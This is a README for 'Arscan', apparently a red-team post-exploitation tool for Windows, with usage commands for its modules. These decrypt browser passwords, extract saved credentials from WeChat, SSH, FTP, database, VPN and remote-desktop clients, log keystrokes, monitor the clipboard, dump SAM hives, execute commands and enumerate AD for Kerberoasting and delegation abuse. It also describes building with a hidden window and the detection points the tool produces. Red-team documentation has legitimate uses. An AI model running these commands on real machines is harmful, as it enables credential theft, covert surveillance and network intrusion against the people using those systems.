# Arscan

Windows 主机信息收集工具。Win32 API 直调，单 EXE，无依赖。

## Quick Start

```bash
go build -ldflags="-s -w" -o arscan.exe .

arscan evaluate        # 快速跑一圈
arscan evaluate -full  # 全量枚举
```

## Modules

| 命令 | 功能 |
|------|------|
| `system` | OS 版本、主机名、用户、环境变量 |
| `network` | IP 配置、连接状态、路由、ARP、WiFi 密码 |
| `process` | 进程列表、服务枚举、任务映射 |
| `user` | 用户列表、管理员组、特权、会话、密码策略 |
| `hardware` | CPU、内存、磁盘 |
| `security` | 补丁、软件、Defender、防火墙、RDP 状态 |
| `credential` | Chrome/Edge 密码解密、凭据管理器 |
| `credapps` | 应用密码（微信/SecureCRT/WinSCP/FileZilla/MobaXterm/Xmanager/FinalShell/数据库客户端/VPN/ToDesk/向日葵/TeamViewer/拼音/Firefox） |
| `desktop` | 窗口枚举、键盘记录 |
| `clipboard` | 剪贴板获取与监控 |
| `domain` | 域/工作组、信任关系、域控发现 |
| `ad` | LDAP 域控枚举（密码或 NTLM hash） |
| `history` | 命令历史（PowerShell/CMD/PSReadLine） |
| `runmru` | Run MRU 历史 |
| `files` | 用户桌面与下载文件枚举 |
| `rdphist` | RDP 连接历史 |
| `iis` | IIS 站点与配置信息 |
| `swinfo` | 已安装软件分类（用户/系统） |
| `postex` | 后渗透（截图/SAM 导出/命令执行） |
| `evaluate` | 快速评估 / 全量枚举 |

所有模块支持 **无参跑全部** 或 **指定子命令查单项**。
部分模块支持 **交互式模式**（加 `-i` 参数），弹出菜单勾选要查的项目。

### system — 系统信息

```bash
arscan system os           # 系统版本、Build 号
arscan system hostname     # 计算机名
arscan system user         # 当前用户名
arscan system env          # 环境变量
arscan system whoami       # 完整 Token 信息（用户 + 组 + 特权）
```

### network — 网络信息

```bash
arscan network             # 全部
arscan network -i          # 交互式勾选要查看的信息
arscan network ipconfig    # IP、DNS、网关、MAC
arscan network netstat     # TCP / UDP 活动连接
arscan network route       # 路由表
arscan network arp         # ARP 缓存
arscan network wifi        # WiFi 配置文件 + 明文密码
```

WiFi 密码通过 `WlanGetProfile` + `WLAN_PROFILE_GET_PLAINTEXT_KEY` 直接获取明文。

### process — 进程与服务

```bash
arscan process             # 全部
arscan process list        # 进程列表（PID / PPID / 线程数 / 优先级）
arscan process services    # 运行中的服务
arscan process taskmap     # 进程→服务映射
```

### user — 用户与权限

```bash
arscan user                # 全部
arscan user list           # 本地用户
arscan user admins         # Administrators 组成员
arscan user privs          # 当前进程特权
arscan user sessions       # 登录会话
arscan user policy         # 密码策略
```

### hardware — 硬件信息

```bash
arscan hardware            # 全部
arscan hardware cpu        # CPU 架构 / 核心数
arscan hardware memory     # 物理内存 / 虚拟内存
arscan hardware disk       # 磁盘分区
```

### security — 安全配置

```bash
arscan security            # 全部
arscan security -i         # 交互式勾选要检查的项目
arscan security patches    # 已安装补丁
arscan security software   # 已安装软件
arscan security defender   # Defender 服务 + 实时保护
arscan security firewall   # 防火墙规则
arscan security rdp        # 远程桌面开关
```

### credential — 浏览器密码

```bash
arscan credential              # Chrome + Edge + 凭据管理器
arscan credential chrome       # Chrome 已保存密码
arscan credential edge         # Edge 已保存密码（SQLite, v20 需 SYSTEM）
arscan credential edge-mem     # Edge 内存扫描（无需 SYSTEM）
arscan credential vault        # Windows 凭据管理器
arscan credential -i           # 交互式选择要导出的凭据源
```

解密流程：`Local State` → DPAPI 解密 AES 密钥 → `Login Data` SQLite → AES-256-GCM 解密。

Chrome 127+ (v20) 引入 Application-Bound Encryption，密钥经 SYSTEM DPAPI 加密，普通用户解不了。`edge-mem` 通过 `ReadProcessMemory` 扫 Edge 进程内存拿明文。

### credapps — 应用密码

```bash
arscan credapps                           # 全部
arscan credapps -i                        # 交互式分类菜单选择（推荐）
arscan credapps wechat                    # 微信（内存扫描）
arscan credapps securecrt                 # SecureCRT
arscan credapps winscp                    # WinSCP
arscan credapps filezilla                 # FileZilla
arscan credapps mobaxterm                 # MobaXterm
arscan credapps xmanager                  # Xmanager / Xshell
arscan credapps finalshell                # FinalShell
arscan credapps navicat / dbeaver         # 数据库客户端
arscan credapps heidisql / plsql / sqlyog # 数据库客户端
arscan credapps vpn                       # VPN/拨号凭据
arscan credapps todesk                    # ToDesk
arscan credapps sunlogin                  # 向日葵
arscan credapps teamviewer                # TeamViewer
arscan credapps pinyin                    # 微软拼音输入法
arscan credapps firefox                   # Firefox 配置文件
```

`credapps -i` 交互式菜单按分类展示：
```
  Messaging:     WeChat
  SSH/Telnet:    SecureCRT
  FTP/SFTP:      WinSCP, FileZilla
  Terminals:     MobaXterm, Xmanager, FinalShell
  Database:      Navicat, DBeaver, HeidiSQL, PL/SQL Developer, SQLyog
  Remote Desktop: ToDesk, Sunlogin, TeamViewer
  VPN:           VPN/拨号凭据
  Other:         Pinyin IME, Firefox
```

### desktop — 桌面信息

```bash
arscan desktop                  # 窗口列表 + 键盘记录器状态
arscan desktop windows          # 可见窗口（标题、进程、PID）
arscan desktop keylogger        # 键盘记录（默认 15 秒）
arscan desktop keylogger -t 30  # 指定秒数
arscan desktop keylogger --live # 实时逐键打印
arscan desktop keylogger -o log.txt  # 输出到文件
```

键盘记录通过 `SetWindowsHookEx(WH_KEYBOARD_LL)` 实现，自动追踪窗口焦点。

### clipboard — 剪贴板

```bash
arscan clipboard                    # 当前内容（文本 + 图片）
arscan clipboard monitor            # 监控变更（默认 15 秒）
arscan clipboard monitor -t 30      # 指定秒数
arscan clipboard monitor --live     # 实时逐条打印
arscan clipboard monitor -o log.txt # 输出到文件
arscan clipboard history            # Win+V 剪贴板历史（Windows 10 1809+）
```

通过 `GetClipboardSequenceNumber` 轮询变更，每条记录带时间戳和来源窗口。图片/长文本自动保存到 exe 同级目录。

剪贴板历史通过读取 `%LOCALAPPDATA%\Microsoft\Windows\Clipboard\ClipboardHistory.db` SQLite 数据库获取，需先在系统设置中开启剪贴板历史（设置 > 系统 > 剪贴板 > 剪贴板历史记录）。

### domain — 域信息

```bash
arscan domain info      # 域 / 工作组
arscan domain trusts    # 域信任关系
arscan domain dc        # 域控制器发现
```

### ad — AD 枚举

通过 LDAP 直连域控制器，需 DC 的 389/636 端口可达。

```bash
# 密码认证
arscan ad --dc 192.168.1.10 -d redteam.lab -u admin -p 'P@ssword' all

# NTLM hash
arscan ad --dc 192.168.1.10 -d redteam.lab -u admin \
  -H 'AAD3B435B51404EEAAD3B435B51404EE:31D6CFE0D16AE931B73C59D7E0C089C0' all

# LDAPS (636)
arscan ad --dc 192.168.1.10 -d redteam.lab -u admin -p 'pass' --tls user list

# StartTLS (389)
arscan ad --dc 192.168.1.10 -d redteam.lab -u admin -p 'pass' --starttls basic
```

支持的动作：

| 动作 | 查什么 |
|------|--------|
| `basic` | 域版本 / SID / MAQ / 密码策略 |
| `user list` | 所有用户 |
| `user useful` | 非禁用用户 |
| `user high` | 高权限用户 |
| `user locked / disabled / noexpire / mail` | 过滤条件 |
| `computer / dc` | 计算机 / 域控列表 |
| `group` | 域 / Enterprise / Backup 管理员组 |
| `spn` | 服务主体名称 |
| `gpo / ou` | 组策略 / 组织单位 |
| `trusts` | 域信任 |
| `exchange` | Exchange 服务器 |
| `adcs` | 证书服务 |
| `dns` | DNS 记录 |
| `laps` | LAPS 状态 + 密码 |
| `krbtgt` | krbtgt 最后修改时间 |
| `backdoor` | MAQ / AS-REP / Kerberoast / 委派 / RBCD / SIDHistory |
| `all` | 以上全部 |

### history — 命令历史

```bash
arscan history              # PowerShell + CMD + PSReadLine 历史
```

读取 `ConsoleHost_history.txt` 和注册表 RunMRU。

### files — 用户文件

```bash
arscan files                # 枚举所有用户桌面和下载目录
```

扫描所有非系统用户的 Desktop / Downloads 目录，列出文件名、大小、修改时间。

### rdphist — RDP 历史

```bash
arscan rdphist              # RDP 出站/入站连接历史
```

### iis — IIS 信息

```bash
arscan iis                  # IIS 版本、站点、wwwroot
```

### swinfo — 软件分类

```bash
arscan swinfo               # 已安装软件（用户安装 vs 系统安装）
```

根据 InstallLocation 路径判断软件归属。

### postex — 后渗透

```bash
arscan postex screenshot                # 交互式截图菜单
arscan postex screenshot [options]      # 命令行模式
  --screen N      -1=全部, 0=主屏, 1+=指定屏幕
  --format fmt    jpeg, png, bmp（默认 jpeg）
  --quality N     JPEG 质量 1-100（默认 85）
  --scale N       缩放百分比 10-100（默认 100）
  --output path   保存路径
  --base64        输出 base64 到 stdout
  --list-screens  列出所有显示器
arscan postex listScreens               # 列出显示器信息
arscan postex samsave [output_dir]      # 导出 SAM/SYSTEM/SECURITY hive
arscan postex exec <command>            # 执行 shell 命令
```

截图功能对比之前大幅增强：
- **多格式输出**：JPEG（默认，有损压缩）、PNG（无损）、BMP（原始）
- **缩放**：等比缩放 + `golang.org/x/image/draw` 高质量三次插值
- **多显示器选择**：可指定全屏/主屏/某一屏幕
- **CAPTUREBLT**：捕获分层窗口（覆盖层、透明窗口等），原 `SRCCOPY` 会遗漏
- **Base64 输出**：适合文本信道外传
- **无参自动进入交互式菜单**：逐步选择屏幕、格式、质量、缩放、输出方式

示例：
```bash
arscan postex screenshot                          # 交互式
arscan postex screenshot --screen 0 --format png  # 主屏 PNG
arscan postex screenshot --screen -1 --scale 50   # 全屏 50% 缩放
arscan postex screenshot --screen 2 --base64      # 第二屏 base64 输出
```

SAM 导出通过 `reg save`，需管理员权限。

### evaluate — 评估

```bash
arscan evaluate             # 关键模块速查
arscan evaluate -full       # 全量枚举无遗漏
```

## Build

```bash
# 标准
go build -ldflags="-s -w" -o arscan.exe .

# 隐藏窗口
go build -ldflags="-s -w -H=windowsgui" -o arscan.exe .

# 交叉编译
GOOS=windows GOARCH=amd64 go build -ldflags="-s -w" -o arscan.exe .
```

需 Go 1.21+，目标 `windows/amd64`。

## OPSEC

| 行为 | 检测点 |
|------|--------|
| Win32 API 直调 | 无进程创建事件 (4688) |
| 注册表读取 | Sysmon EID 12/13/14 |
| 键盘钩子 | Sysmon EID 8 |
| Edge 内存扫描 | Sysmon EID 10 (ProcessAccess) |
| AD LDAP 查询 | DC 侧登录日志 (4624) |
| 服务枚举 | Sysmon EID 11 (CreateKey) |

## Disclaimer

- 仅供 **授权安全测试、红队评估** 使用
- 部分功能需 **管理员权限**：服务枚举、会话枚举、域信任/域控发现、SAM 导出
- AD 模块需 DC 可达（389/636）
- **未经授权使用可能违反法律法规，使用者自行承担一切责任**

---

项目结构：`main.go` 入口 + 各模块独立 `.go` 文件，全在根目录，`go build` 即得。
